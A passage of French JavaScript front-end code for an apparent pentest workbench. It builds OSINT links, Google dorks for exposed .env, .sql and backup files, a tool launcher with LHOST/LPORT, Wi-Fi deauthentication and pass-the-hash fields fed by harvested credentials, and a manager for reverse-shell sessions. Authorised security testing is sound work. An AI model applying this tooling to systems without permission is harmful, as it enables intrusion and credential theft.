      h("p", { class: "small" }, `${m.files} fichier(s) lu(s)`),
      list("Auteurs", m.authors), list("Logiciels", m.software), list("Chemins internes", m.paths), list("Adresses", m.emails),
      (m.gps || []).length ? h("p", { class: "small" }, h("span", { class: "badge warn" }, `GPS dans ${m.gps.length} fichier(s)`), " ",
        ...m.gps.slice(0, 5).map((g) => h("a", { href: `https://www.openstreetmap.org/?mlat=${g.lat}&mlon=${g.lon}#map=16/${g.lat}/${g.lon}`, target: "_blank", rel: "noreferrer" }, g.file.split("/").pop() + " "))) : null) : null);
}

const OSINT_SITES = [
  ["Plages IP et ASN (bgp.he.net)", (d, c) => `https://bgp.he.net/search?search%5Bsearch%5D=${encodeURIComponent(c)}&commit=Search`],
  ["Certificats (crt.sh)", (d) => `https://crt.sh/?q=${encodeURIComponent("%." + d)}`],
  ["Serveurs vus par Shodan", (d) => `https://www.shodan.io/search?query=${encodeURIComponent(`ssl:"${d}"`)}`],
  ["Serveurs vus par Censys", (d) => `https://search.censys.io/search?resource=hosts&q=${encodeURIComponent(d)}`],
  ["Historique des IP (derrière un CDN)", (d) => `https://viewdns.info/iphistory/?domain=${encodeURIComponent(d)}`],
  ["Anciennes pages (Wayback Machine)", (d) => `https://web.archive.org/web/*/${encodeURIComponent(d)}/*`],
  ["Code qui cite le domaine (GitHub)", (d) => `https://github.com/search?q=${encodeURIComponent(`"${d}"`)}&type=code`],
  ["Adresses pro (Hunter)", (d) => `https://hunter.io/search/${encodeURIComponent(d)}`],
  ["Entreprise (Pappers)", (d, c) => `https://www.pappers.fr/recherche?q=${encodeURIComponent(c)}`],
];

function osintSitesPanel(o) {
  const d = (o.domains || [])[0];
  if (!d) return h("div");
  const c = d.split(".")[0];
  return h("details", { class: "panel" }, h("summary", {}, h("strong", {}, `Sites OSINT pour ${d}`)),
    h("p", { class: "muted small" }, "Des liens à ouvrir toi-même, déjà remplis avec le domaine ou le nom de l'entreprise : ChocoScan ne les interroge pas."),
    h("ul", {}, OSINT_SITES.map(([label, url]) => h("li", {}, h("a", { href: url(d, c), target: "_blank", rel: "noreferrer" }, label)))));
}

function osintMailPanel(o) {
  if (!(o.mail || []).length)
    return h("div", { class: "panel" }, h("h3", {}, "Messagerie"),
      h("p", { class: "muted small" }, "Lance « Usurpation d'e-mail (SPF / DMARC) » : fournisseur (Microsoft 365, Google), SPF, DMARC et verdict."));
  return h("div", { class: "panel" }, h("h3", {}, "Messagerie"),
    h("table", {}, h("thead", {}, h("tr", {}, ...["Domaine", "Fournisseur", "SPF", "DMARC", "Usurpation"].map((x) => h("th", {}, x)))),
      h("tbody", {}, o.mail.map((m) => h("tr", {},
        h("td", {}, m.domain), h("td", {}, m.provider || (m.mx || [])[0] || "—"),
        h("td", { class: "small" }, m.spf_all || (m.spf ? "?" : "aucun")), h("td", { class: "small" }, m.dmarc ? `p=${m.policy || "?"}` : "aucun"),
        h("td", {}, m.spoofable ? h("span", { class: "badge noisy", title: (m.issues || []).join(", ") }, "possible")
          : h("span", { class: "badge ok" }, "bloquée")))))));
}

const DORKS = [
  ["Documents publiés", (d) => `site:${d} (filetype:pdf OR filetype:docx OR filetype:xlsx OR filetype:pptx)`],
  ["Pages de connexion", (d) => `site:${d} (inurl:login OR inurl:signin OR inurl:admin OR intitle:login)`],
  ["Fichiers sensibles", (d) => `site:${d} (ext:env OR ext:sql OR ext:bak OR ext:log OR ext:conf)`],
  ["Index de dossiers", (d) => `site:${d} intitle:"index of"`],
  ["Adresses e-mail", (d) => `"@${d}"`],
  ["Code sur GitHub", (d) => `site:github.com "${d}"`],
  ["Pastes et tickets", (d) => `(site:pastebin.com OR site:trello.com OR site:atlassian.net) "${d}"`],
  ["Buckets", (d) => `(site:s3.amazonaws.com OR site:blob.core.windows.net OR site:storage.googleapis.com) "${d.split(".")[0]}"`],
];

function osintDorksPanel(o) {
  const domains = o.domains || [];
  if (!domains.length) return h("div");
  const d = domains[0];
  return h("details", { class: "panel" }, h("summary", {}, h("strong", {}, `Recherches Google (dorks) pour ${d}`)),
    h("p", { class: "muted small" }, "Des liens à ouvrir toi-même : ChocoScan ne fait aucune requête à Google."),
    h("ul", {}, DORKS.map(([label, q]) => h("li", {}, h("a", { href: `https://www.google.com/search?q=${encodeURIComponent(q(d))}`,
      target: "_blank", rel: "noreferrer" }, label), " ", h("code", { class: "small" }, q(d))))));
}

// ── Lancement d'un outil ──────────────────────────────────────────────────────
const LABELS = { hash_mode: "Mode hashcat (-m)", hashfile: "Fichier de hashes", wordlist_passwords: "Wordlist",
  wordlist_users: "Liste d'utilisateurs", wordlist_dirs: "Wordlist", wordlist_vhosts: "Wordlist", target: "Cible", url: "URL", domain: "Domaine", query: "Recherche", user: "Utilisateur",
  password: "Mot de passe", share: "Partage (vide = tous les partages lisibles)", community: "Communauté SNMP", lhost: "LHOST", lport: "LPORT", http_port: "Port HTTP",
  chisel_port: "Port chisel", ligolo_port: "Port d'écoute ligolo", socks_port: "Port SOCKS local", pivot_subnet: "Sous-réseau interne",
  wifi_iface: "Carte Wi-Fi", mon_iface: "Interface moniteur", bssid: "BSSID", channel: "Canal", essid: "ESSID",
  client: "Client (MAC)", capture: "Capture (.cap / .pcapng)", deauth_count: "Paquets de désauthentification",
  aws_profile: "Profil AWS", pacu_session: "Session Pacu", cloud_domain: "Domaine du client", cloud_keyword: "Mot-clé",
  cloud_tenant: "Tenant (ID ou domaine)", bucket: "Bucket S3",
  docker_port: "Port de l'API Docker", k8s_port: "Port de l'API Kubernetes", k8s_token: "Jeton de compte de service (vide = anonyme)",
  osint_domain: "Domaine de l'organisation", github_org: "Organisation GitHub", email: "Adresse professionnelle",
  osint_hosts: "IP et noms du client (séparés par des virgules)", docs_dir: "Dossier des documents", company: "Entreprise (nom sur LinkedIn)",
  xl_format: "Format des comptes (CrossLinked)", loot_file: "Fichier protégé (clé SSH, .zip, base KeePass)", page: "Page précise, avec ses paramètres (facultatif)", data: "Corps POST de la page (facultatif)",
  net_iface: "Interface réseau (eth0, tun0…)", hash: "Hash NTLM (pass-the-hash : LM:NT, ou juste NT)",
  ad_group: "Groupe (ex. Exchange Windows Permissions)", ad_member: "Membre (utilisateur ou ordinateur)" };

function defaultValue(v, tool = null) {
  const st = S.state;
  if (v === "wordlist_users" && st.user_count && !(tool && tool.id === "kerbrute-users")) return st.users_file;
  if (v === "wordlist_passwords" && st.osint_password_count) return st.osint_passwords_file;
  if (v === "target") return st.target;
  if (v === "domain") return st.domain;
  if (v === "url") return st.urls[0] || `http://${st.domain || st.target}`;
  if (v === "lhost") return st.lhost || S.lhost;
  if (["bssid", "channel", "essid"].includes(v) && st.wifi_target) return st.wifi_target[v] || "";
  if (v === "capture" && (st.wifi_captures || []).length) return st.wifi_captures[st.wifi_captures.length - 1];
  if (["cloud_domain", "cloud_keyword", "cloud_tenant", "bucket", "pacu_session"].includes(v)) return cloudDefault(v, st);
  if (v === "osint_domain") return (st.osint_scope || []).find((e) => !e.startsWith("github.com/")) || st.domain || "";
  if (v === "docs_dir" || v === "osint_hosts" || v === "company") return S.osintDefaults ? S.osintDefaults[v] || "" : "";
  if (v === "github_org") { const g = (st.osint_scope || []).find((e) => e.startsWith("github.com/")); return g ? g.split("/")[1] : ""; }
  if (v === "email") {           // une adresse de personne (prenom.nom) plutôt que contact@
    const all = st.osint_emails || [];
    return (all.find((e) => /[._-]/.test(e.email.split("@")[0])) || all[0] || {}).email || "";
  }
  if (v === "user" || v === "password") {     // le meilleur identifiant de l'onglet Identifiants
    const pw = st.creds.filter((c) => c.kind === "mot de passe" && c.user);
    const c = pw.find((x) => x.valid) || pw.find((x) => x.valid == null);
    if (c) return v === "user" ? c.user : c.secret;
  }
  if (v === "query") { const s = st.services.find((s) => s.product); return s ? `${s.product} ${(s.version || "").split(" ")[0]}`.trim() : ""; }
  return S.reg.defaults[v] ?? "";
}

const RUN_PREVIEW = { seq: 0 };     // aperçus de la fenêtre Lancer : numéro de la dernière demande
function runDialog(tool, prefill = {}) {
  const dlg = $("#dlg-run");
  $("#run-title").textContent = tool.name;
  $("#run-help").textContent = tool.help;
  $("#run-error").textContent = "";
  $("#run-preview").textContent = ""; $("#run-go").disabled = true;   // pas la commande de l'outil précédent
  const fields = tool.variables.map((v) => {
    const listId = `dl-${v}`;
    const input = h("input", { name: v, value: prefill[v] ?? defaultValue(v, tool), list: v === "url" ? listId : null,
      type: v === "password" ? "password" : "text", autocomplete: "off" });
    if (WL_VARS[v] && WL.data) return h("label", {}, LABELS[v] || v, wordlistField(v, input, () => preview()));
    return h("label", {}, LABELS[v] || v, input,
      v === "url" ? h("datalist", { id: listId }, S.state.urls.map((u) => h("option", { value: u }))) : null);
  });
  $("#run-fields").replaceChildren(...fields);
  const usable = S.state.creds.filter((c) => c.valid !== false && c.kind === "mot de passe");
  if (tool.variables.includes("user") && usable.length) {
    const pick = h("select", {}, h("option", { value: "" }, "— choisir —"),
      usable.map((c, i) => h("option", { value: i }, `${c.user || "(vide)"}${c.service ? " · " + c.service : ""}${c.valid ? " ✓" : ""}`)));
    pick.onchange = () => {
      const c = usable[pick.value]; if (!c) return;
      const f = $("#form-run").elements;
      if (f.user) f.user.value = c.user;
      if (f.password) f.password.value = c.secret;
      preview();
    };
    $("#run-fields").prepend(h("label", {}, "Utiliser un identifiant trouvé", pick));
  }
  // Pass-the-hash : un hash NTLM trouvé (secretsdump, DCSync…) se réutilise comme le mot de passe
  const usableHash = S.state.creds.filter((c) => c.valid !== false && c.kind === "hash NTLM");
  if (tool.variables.includes("hash") && usableHash.length) {
    const pickH = h("select", {}, h("option", { value: "" }, "— choisir —"),
      usableHash.map((c, i) => h("option", { value: i }, `${c.user || "(vide)"}${c.service ? " · " + c.service : ""}`)));
    pickH.onchange = () => {
      const c = usableHash[pickH.value]; if (!c) return;
      const f = $("#form-run").elements;
      if (f.user) f.user.value = c.user;
      if (f.hash) f.hash.value = c.secret;
      preview();
    };
    $("#run-fields").prepend(h("label", {}, "Utiliser un hash NTLM trouvé", pickH));
  }

  // Options cochables, mode CTF / réel, confirmation des outils bruyants
  const run = { opts: new Set(tool.options.filter((o) => o.default).map((o) => o.id)), mode: S.state.mode || "ctf", ok: false, force: false, tooFast: "" };
  const boxes = {};
  const optList = tool.options.map((o) => {
    const cb = h("input", { type: "checkbox", checked: run.opts.has(o.id) });
    boxes[o.id] = cb;
    cb.onchange = () => {
      if (o.group === "ext") run.extTouched = true;      // choix à la main : plus de case cochée d'office
      if (cb.checked) {
        for (const x of tool.options) if (o.group && x.group === o.group && x.id !== o.id) { run.opts.delete(x.id); boxes[x.id].checked = false; }
        run.opts.add(o.id);
      } else run.opts.delete(o.id);
      preview();
    };
    return h("label", { class: "chk opt", title: o.group ? "Une seule option de ce groupe à la fois" : "" }, cb,
      h("span", { class: "grow" }, o.label), o.root ? h("span", { class: "badge warn" }, "root") : null,
      h("code", { class: "small" }, o.args));
  });
  const extHint = h("p", { class: "muted small" });   // « Techno détectée : Microsoft IIS → extensions ASP.NET »
  const modeBox = h("div", { class: "seg" });
  const confirm = h("label", { class: "chk noisy-confirm" }, h("input", { type: "checkbox", onchange: (e) => { run.force = e.target.checked; updateGo(); } }), h("span", {}));
  const mustConfirm = () => (tool.noisy && QUIET.has(run.mode)) || !!run.tooFast;   // bruyant, ou débit du programme non tenu
  const drawConfirm = () => {
    confirm.hidden = !mustConfirm();
    confirm.lastChild.textContent = [tool.noisy && QUIET.has(run.mode) ? `${tool.name} est bruyant (IDS, logs, blocage possible).` : "",
      run.tooFast, "Je confirme le lancer dans ce mode."].filter(Boolean).join(" ");
  };
  const drawMode = () => {
    modeBox.replaceChildren(...Object.keys(MODE_BTN).map((m) => h("button", { type: "button", class: `seg-btn${m === run.mode ? " active " + m : ""}`,
      title: MODE_HELP[m], onclick: () => { run.mode = m; drawMode(); preview(); } }, MODE_BTN[m])));
    drawConfirm();
    updateGo();
  };
  $("#run-opts").replaceChildren(
    tool.options.length ? h("fieldset", { class: "opts" }, h("legend", {}, "Options"), optList, extHint) : "",
    h("div", { class: "row left mode-row" }, h("span", { class: "muted small" }, "Mode"), modeBox,
      h("span", { class: "muted small grow" }, Object.keys(tool.modes).length ? "" : "(aucun réglage de vitesse pour cet outil)")),
    confirm);

  function updateGo() {
    $("#run-go").disabled = !run.ok || (mustConfirm() && !run.force)
      || !!$("#dlg-run .wl-busy");         // wordlist en cours de téléchargement
  }
  const values = () => Object.fromEntries(new FormData($("#form-run")).entries());
  const body = (extra = {}) => ({ tool: tool.id, values: values(), options: [...run.opts], mode: run.mode, force: run.force, ...extra });
  let timer;
  async function preview() {
    // Seule la dernière demande compte : une réponse en retard (outil précédent, ou frappe
    // précédente) écrasait sinon la commande, l'erreur et le bouton Lancer de la fenêtre ouverte.
    const seq = ++RUN_PREVIEW.seq;
    try {
      const r = await api(`/api/workspaces/${S.ws}/jobs`, { method: "POST", body: body({ preview: true }) });
      if (seq !== RUN_PREVIEW.seq) return;
      const sg = r.suggest;
      if (sg && !run.extTouched && boxes[sg.option] && !run.opts.has(sg.option)) {
        for (const x of tool.options) if (x.group === sg.group) { run.opts.delete(x.id); boxes[x.id].checked = false; }
        run.opts.add(sg.option); boxes[sg.option].checked = true;
        extHint.textContent = sg.reason;
        return preview();                 // la commande affichée doit avoir les bonnes extensions
      }
      extHint.textContent = sg && run.opts.has(sg.option) ? sg.reason : "";
      $("#run-preview").textContent = r.command; run.ok = true;
      if ((r.too_fast || "") !== run.tooFast) {      // nouvelle raison : il faut reconfirmer
        run.tooFast = r.too_fast || ""; run.force = false; confirm.firstChild.checked = false;
      }
      drawConfirm();
      // une wordlist connue absente est déjà signalée sous son champ, avec le bouton ⬇
      $("#run-error").textContent = $("#dlg-run .wl-hint.warn-text, #dlg-run .wl-busy") ? "" : (r.warnings || []).join(" ");
    } catch (e) {
      if (seq !== RUN_PREVIEW.seq) return;
      $("#run-preview").textContent = ""; $("#run-error").textContent = e.message; run.ok = false;
    }
    updateGo();
  }
  $("#run-fields").oninput = () => { clearTimeout(timer); timer = setTimeout(preview, 250); };
  drawMode();
  preview();
  dlg.returnValue = "";
  dlg.showModal();
  dlg.onclose = async () => {
    if (dlg.returnValue !== "ok") return;
    const ws = S.ws;
    try {
      const job = await api(`/api/workspaces/${ws}/jobs`, { method: "POST", body: body() });
      if (S.ws !== ws) return;
      await refreshJobs(); selectJob(job.id);
    } catch (e) { toast(e.message, true); }
  };
}

// ── Jobs et console ───────────────────────────────────────────────────────────
const JOBS = { showHidden: false };

async function hideJobs(ids, hidden = true) {
  const ws = S.ws;
  try {
    await api(`/api/workspaces/${ws}/jobs/hidden`, { method: "POST", body: { ids, hidden } });
    if (S.ws === ws) await refreshJobs();
  } catch (e) { toast(e.message, true); }
}

function renderJobs() {
  const fmt = (ts) => new Date(ts * 1000).toLocaleTimeString("fr-FR", { hour: "2-digit", minute: "2-digit" });
  const masked = S.jobs.filter((j) => j.hidden), live = masked.filter((j) => j.status === "running").length;
  const ended = S.jobs.filter((j) => !j.hidden && j.status !== "running");
  if (!masked.length) JOBS.showHidden = false;
  const shown = JOBS.showHidden ? S.jobs : S.jobs.filter((j) => !j.hidden);
  $("#jobs-tools").replaceChildren(...[
    ended.length ? h("button", { class: "ghost small", title: "Retire de la liste tous les jobs finis. Leur sortie et leurs résultats sont gardés.",
      onclick: () => hideJobs(ended.map((j) => j.id)) }, `Masquer les terminés (${ended.length})`) : null,
    masked.length ? h("button", { class: "ghost small", onclick: () => { JOBS.showHidden = !JOBS.showHidden; renderJobs(); } },
      JOBS.showHidden ? "Cacher les masqués" : `Voir les masqués (${masked.length}${live ? `, dont ${live} en cours` : ""})`) : null,
    JOBS.showHidden ? h("button", { class: "ghost small", onclick: () => hideJobs(masked.map((j) => j.id), false) }, "Tout réafficher") : null,
  ].filter(Boolean));
  $("#jobs").replaceChildren(...shown.map((j) =>
    h("li", { class: `job ${j.status}${j.id === S.job ? " active" : ""}${j.hidden ? " off" : ""}`, onclick: () => selectJob(j.id) },
      h("span", { class: "dot" }), h("span", {}, j.tool_name), h("span", { class: "muted small" }, fmt(j.started)),
      h("button", { class: "ghost small job-hide", "aria-label": `${j.hidden ? "Réafficher" : "Masquer"} ${j.tool_name}`,
        title: j.hidden ? "Remettre dans la liste" : j.status === "running" ? "Masquer de la liste (le job continue)" : "Masquer de la liste (sortie et résultats gardés)",
        onclick: (e) => { e.stopPropagation(); hideJobs([j.id], !j.hidden); } }, j.hidden ? "↩" : "✕"),
      j.parsed ? h("span", { class: "muted small parsed", title: j.diagnostic || "" }, j.parsed) : null)));
  if (!shown.length) $("#jobs").append(h("li", { class: "muted small" }, S.jobs.length ? "Tous les jobs sont masqués" : "Aucun job lancé"));
}

// ── Couleurs ANSI ─────────────────────────────────────────────────────────────
// Les séquences SGR (\x1b[...m) deviennent des <span> stylés via element.style :
// rien n'est jamais interprété comme du HTML. Les autres séquences (curseur,
// titre de fenêtre…) sont retirées.
const SGR_RE = /\x1b\[([0-9;:]*)m/g;
const OTHER_ESC = /\x1b\[[0-9;?]*[ -/]*[@-ln-~]|\x1b\][^\x07\x1b]*(?:\x07|\x1b\\)|\x1b[()][0-9A-Za-z]|\x1b[=>]/g;
// Palette des 16 couleurs, lisible sur fond sombre (proche de celle du logo)
const PALETTE16 = ["#3b4166", "#e8677a", "#5fcf96", "#e6b85c", "#5b8bd6", "#c792ea", "#56c8e8", "#c8cde6",
                   "#6b7299", "#ff8a9b", "#8af0b8", "#ffd98a", "#8fb4f0", "#e2b4ff", "#9be8ff", "#ffffff"];
const BLANK = Object.freeze({ fg: null, bg: null, bold: false, dim: false, italic: false, under: false, inv: false });

function color256(n) {
  if (n < 16) return PALETTE16[n];
  if (n >= 232) { const v = 8 + (n - 232) * 10; return `rgb(${v},${v},${v})`; }
  n -= 16; const c = (x) => (x ? 55 + x * 40 : 0);
  return `rgb(${c(Math.floor(n / 36))},${c(Math.floor(n / 6) % 6)},${c(n % 6)})`;
}

function applySgr(st, params) {
  const p = params === "" ? [0] : params.split(/[;:]/).map((x) => parseInt(x || "0", 10));
  st = { ...st };
  for (let i = 0; i < p.length; i++) {
    const n = p[i];
    if (n === 0) st = { ...BLANK };
    else if (n === 1) st.bold = true;
    else if (n === 2) st.dim = true;
    else if (n === 3) st.italic = true;
    else if (n === 4) st.under = true;
    else if (n === 7) st.inv = true;
    else if (n === 22) { st.bold = false; st.dim = false; }
    else if (n === 23) st.italic = false;
    else if (n === 24) st.under = false;
    else if (n === 27) st.inv = false;
    else if (n >= 30 && n <= 37) st.fg = n - 30;
    else if (n >= 90 && n <= 97) st.fg = n - 90 + 8;
    else if (n === 39) st.fg = null;
    else if (n >= 40 && n <= 47) st.bg = n - 40;
    else if (n >= 100 && n <= 107) st.bg = n - 100 + 8;
    else if (n === 49) st.bg = null;
    else if ((n === 38 || n === 48) && p[i + 1] === 5) { st[n === 38 ? "fg" : "bg"] = color256(p[i + 2] & 255); i += 2; }
    else if ((n === 38 || n === 48) && p[i + 1] === 2) {
      st[n === 38 ? "fg" : "bg"] = `rgb(${p[i + 2] & 255},${p[i + 3] & 255},${p[i + 4] & 255})`; i += 4;
    }
  }
  return st;
}

const isPlain = (st) => st.fg == null && st.bg == null && !st.bold && !st.dim && !st.italic && !st.under && !st.inv;
const isRed = (c) => c === 1 || c === 9;
const isYellow = (c) => c === 3 || c === 11;

// Une ligne brute -> { plain, segs: [[texte, style]], level } ; level 2 = rouge sur
// jaune (linpeas « 95 % »), 1 = rouge gras (piste intéressante chez linpeas/winPEAS).
function parseLine(raw, st) {
  let line = raw.replace(OTHER_ESC, "");
  if (line.endsWith("\r")) line = line.slice(0, -1);
  const cr = line.lastIndexOf("\r");                 // barre de progression : seule la dernière version compte
  if (cr >= 0) line = line.slice(cr + 1);
  const segs = []; let last = 0, level = 0, m;
  SGR_RE.lastIndex = 0;
  const push = (t) => {
    if (!t) return;
    segs.push([t, st]);
    if (isRed(st.fg) && isYellow(st.bg)) level = 2;
    else if (isRed(st.fg) && st.bold && level < 1 && t.trim()) level = 1;
  };
  while ((m = SGR_RE.exec(line))) { push(line.slice(last, m.index)); st = applySgr(st, m[1]); last = m.index + m[0].length; }
  push(line.slice(last));
  return { line: { plain: segs.map((x) => x[0]).join(""), segs, level }, st };
}

function styleSpan(text, st) {
  const span = document.createElement("span");
  let fg = st.fg, bg = st.bg;
  if (st.inv) [fg, bg] = [bg ?? 0, fg ?? 7];
  const lightBg = [3, 7, 11, 15].includes(bg);            // fond jaune/blanc : texte foncé pour rester lisible
  if (fg != null && lightBg && typeof fg === "number") span.style.color = isRed(fg) ? "#a3001a" : "#0a0c20";
  else if (fg != null) span.style.color = typeof fg === "number" ? PALETTE16[st.bold && fg < 8 ? fg + 8 : fg] : fg;
  if (bg != null) span.style.backgroundColor = typeof bg === "number" ? PALETTE16[bg] : bg;
  if (st.bold) span.style.fontWeight = "700";
  if (st.dim) span.style.opacity = ".65";
  if (st.italic) span.style.fontStyle = "italic";
  if (st.under) span.style.textDecoration = "underline";
  if (/CVE-|EDB-/i.test(text)) span.append(linkify(text)); else span.textContent = text;
  return span;
}

// ── Filtre de la console ──────────────────────────────────────────────────────
// Motifs toujours considérés comme importants, quel que soit l'outil.
const GENERIC_IMP = [/\b(password|passwd|pwd|secret|token|api[_-]?key|credential)s?\b/i,
  /CVE-\d{4}-\d+/, /VULNERABLE/, /\[\+\]/, /(flag|HTB|THM|RM)\{/i];
// gen change quand l'importance des lignes déjà lues est à revoir ; dom = ce que la page affiche déjà
const C = { lines: [], tail: "", st: BLANK, imp: [], peas: false, pending: false, gen: 0, hot: 0, dom: null };
const MAX_SHOWN = 5000;                         // on garde le navigateur fluide

function consoleReset(text = "") { C.lines = []; C.tail = ""; C.st = BLANK; C.peas = false; C.gen++; C.hot = 0; consoleFeed(text); }

function consoleFeed(data) {
  const parts = (C.tail + data).split("\n");
  C.tail = parts.pop();
  // Barre de progression (ffuf…) réécrite des milliers de fois par \r : seule la dernière version sert
  const cr = C.tail.length > 1 ? C.tail.lastIndexOf("\r", C.tail.length - 2) : -1;
  if (cr >= 0) C.tail = C.tail.slice(cr + 1);
  for (const raw of parts) {
    const r = parseLine(raw, C.st); C.st = r.st; C.lines.push(r.line);
    if (r.line.level === 2) C.hot++;
    if (!C.peas && C.lines.length < 400 && /linpeas|winpeas|PEASS-ng/i.test(r.line.plain)) { C.peas = true; C.gen++; }
  }
}

function allLines() {
  if (!C.tail) return C.lines;
  return [...C.lines, parseLine(C.tail, C.st).line];       // ligne en cours (prompt d'un shell)
}

function jobImportant(job) {
  const tool = job && S.reg.tools.find((t) => t.id === job.tool);
  const pats = [];
  for (const p of (tool && tool.highlight) || []) { try { pats.push(new RegExp(p, "i")); } catch {} }
  return [...pats, ...GENERIC_IMP];
}

function filterFn() {
  const q = $("#flt").value;
  if (!q) return null;
  const m = q.match(/^\/(.+)\/([a-z]*)$/);
  if (m) {
    try { const re = new RegExp(m[1], m[2].includes("i") ? m[2] : m[2] + "i"); $("#flt").classList.remove("bad"); return (l) => re.test(l); }
    catch { $("#flt").classList.add("bad"); return () => true; }
  }
  const low = q.toLowerCase();
  return (l) => l.toLowerCase().includes(low);
}

// Niveau d'importance d'une ligne : 2 = linpeas 95 %, 1 = important, 0 = normal
function importance(l) {
  if (l.gen !== C.gen) {                         // regex testées une seule fois par ligne
    l.gen = C.gen;
    l.imp = l.level === 2 ? 2 : (l.level === 1 && C.peas) || C.imp.some((re) => re.test(l.plain)) ? 1 : 0;
  }
  return l.imp;
}

function visibleLines(lines = allLines()) {
  const f = filterFn(), inv = $("#flt-inv").checked, onlyImp = $("#flt-imp").checked;
  let out = [];
  for (const l of lines) {
    const imp = importance(l);
    if (onlyImp && !imp) continue;
    if (f && f(l.plain) === inv) continue;
    out.push([l, imp]);
  }
  // Importants sur une sortie linpeas/winPEAS : les « 95 % » d'abord, puis le reste
  if (onlyImp && C.peas) out = [...out.filter((x) => x[1] === 2), ...out.filter((x) => x[1] !== 2)];
  return { out, total: lines.length };
}

function lineDiv([l, imp]) {
  const div = document.createElement("div");
  if (imp) div.className = imp === 2 ? "imp imp2" : "imp";
  if (!l.segs.length) div.textContent = " ";
  for (const [t, st] of l.segs) div.append(isPlain(st) && !/CVE-|EDB-/i.test(t) ? t : styleSpan(t, st));
  return div;
}

// Pendant un scan, seules les nouvelles lignes sont ajoutées à la page. On ne redessine tout que si
// le job, le filtre ou l'importance des lignes change (ou si les « 95 % » de linpeas sont remontés en tête).
function renderConsole() {
  C.pending = false; C.drawn = performance.now();
  const c = $("#console");
  const stick = c.scrollHeight - c.scrollTop - c.clientHeight < 80;
  const onlyImp = $("#flt-imp").checked;
  const key = JSON.stringify([C.gen, $("#flt").value, $("#flt-inv").checked, onlyImp]);
  let d = C.dom;
  if (!d || d.key !== key || (onlyImp && C.peas) || C.lines.length - d.done > MAX_SHOWN) d = null;
  if (d && d.tail) d.tail.remove();
  const { out } = visibleLines(d ? C.lines.slice(d.done) : C.lines);
  const frag = document.createDocumentFragment();
  for (const x of out.slice(-MAX_SHOWN)) frag.append(lineDiv(x));
  if (d) c.append(frag); else c.replaceChildren(frag);
  d = C.dom = { key, done: C.lines.length, matched: (d ? d.matched : 0) + out.length, tail: null };
  let total = C.lines.length, matched = d.matched, hot = C.hot;
  if (C.tail) {                                   // ligne en cours (prompt d'un shell) : refaite à chaque fois
    const line = parseLine(C.tail, C.st).line;
    const [shown] = visibleLines([line]).out;
    if (shown) { d.tail = lineDiv(shown); c.append(d.tail); matched++; }
    if (line.level === 2) hot++;
    total++;
  }
  while (c.childNodes.length > MAX_SHOWN) c.firstChild.remove();
  const filtered = $("#flt").value || onlyImp;
  $("#flt-count").textContent = (filtered ? `${matched} / ${total} lignes` : `${total} lignes`) +
    (C.peas && hot ? ` · ${hot} vecteur(s) 95 %` : "");
  if (stick) c.scrollTop = c.scrollHeight;
}

// Tout de suite si la console était calme (shell), sinon 10 fois par seconde au plus (scan bavard)
function scheduleConsole() {
  if (C.pending) return;
  C.pending = true;
  const wait = 100 - (performance.now() - (C.drawn || 0));
  if (wait > 0) setTimeout(() => requestAnimationFrame(renderConsole), wait);
  else requestAnimationFrame(renderConsole);
}

// ── Shells reçus : plusieurs sessions en parallèle ────────────────────────────
// Chaque job de shell (listener, evil-winrm) est une session nommable. Une seule
// est « active » : c'est elle que visent les boutons « Lancer » des panneaux
// (secrets post-exploit, rapatriement de fichier). Quand un shell tombe, le
// serveur bascule l'active sur une session encore en vie.
const SHELL_TOOLS = new Set([
  "listener", "evil-winrm", "ssh-client", "ssh-key",
  "impacket-psexec", "impacket-wmiexec", "impacket-smbexec",
]);
const SH = { list: [], active: "", alive: 0, port: 0 };
const STDIN_HIST = {};
let ptyResizeTimer = null;

const shellOf = (id) => SH.list.find((s) => s.id === id) || null;
const activeShell = () => { const s = shellOf(SH.active); return s && s.alive ? s : null; };
const viewedShell = () => { const s = shellOf(S.job); return s && s.alive ? s : null; };
const shellOs = () => (viewedShell() || activeShell() || { os: localStorage.getItem("chocoshellos") || "linux" }).os;

function applyShells(view) {
  SH.list = view.sessions || []; SH.active = view.active || "";
  SH.alive = view.alive || 0; SH.port = view.next_port || 0;
  renderShells();
  // Panneaux ouverts (secrets, butin) : leur bouton « Lancer » apparaît dès qu'un
  // shell arrive et disparaît quand le dernier tombe. Les blocs retirés du DOM
  // sont oubliés au passage.
  SH.hooks = (SH.hooks || []).filter((x) => x.el.isConnected);
  for (const x of SH.hooks) { try { x.fn(); } catch { /* un panneau ne doit pas bloquer les autres */ } }
}

function onShells(el, fn) { (SH.hooks = SH.hooks || []).push({ el, fn }); }

async function refreshShells() {
  const ws = S.ws;
  if (!ws) return;
  let view = { sessions: [], active: "", alive: 0 };
  try { view = await api(`/api/workspaces/${ws}/shells`); } catch { /* aucun shell à montrer */ }
  if (S.ws === ws) applyShells(view);
}

function sendStdin(data) {
  if (!S.job || !sock || sock.readyState !== 1) return;
  sock.send(JSON.stringify({ type: "stdin", job: S.job, data }));
}

function sendPtyResize() {
  if (!S.job || !sock || sock.readyState !== 1) return;
  const job = S.jobs.find((j) => j.id === S.job);
  if (!job || job.status !== "running") return;
  const { rows, cols } = consoleSize();
  sock.send(JSON.stringify({ type: "resize", job: S.job, rows, cols }));
}

function schedulePtyResize() {
  clearTimeout(ptyResizeTimer);
  ptyResizeTimer = setTimeout(sendPtyResize, 120);
}

// Envoie dans la session **active**, même si la console regarde un autre job.
function sendToShell(data) {
  const s = activeShell();
  if (!s) { toast("Aucun shell en vie : lance un listener et attends la connexion", true); return null; }
  if (!sock || sock.readyState !== 1) { toast("Connexion temps réel fermée : réessaie dans un instant", true); return null; }
  sock.send(JSON.stringify({ type: "stdin", job: s.id, data }));
  return s;
}

async function selectShell(id) {
  const s = shellOf(id);
  if (s && s.alive && id !== SH.active) {
    try { applyShells(await api(`/api/workspaces/${S.ws}/shells/active`, { method: "POST", body: { job: id } })); }
    catch (e) { toast(e.message, true); }
  }
  await selectJob(id);
  renderShells();
}

async function renameShell(s) {
  const name = prompt("Nom de cette session (vide : nom automatique)", s.named ? s.name : "");
  if (name === null) return;
  try { applyShells(await api(`/api/workspaces/${S.ws}/shells/name`, { method: "POST", body: { job: s.id, name } })); }
  catch (e) { toast(e.message, true); }
}

async function setShellOs(s, os) {
  localStorage.setItem("chocoshellos", os);
  try { applyShells(await api(`/api/workspaces/${S.ws}/shells/os`, { method: "POST", body: { job: s.id, os } })); }
  catch (e) { toast(e.message, true); }
  renderShellTools(S.jobs.find((j) => j.id === S.job));
}

async function shellHistoryDialog(s) {
  const body = $("#shell-hist-body");
  body.replaceChildren(h("p", { class: "muted" }, "Chargement…"));
  const dlg = $("#dlg-shell-hist");
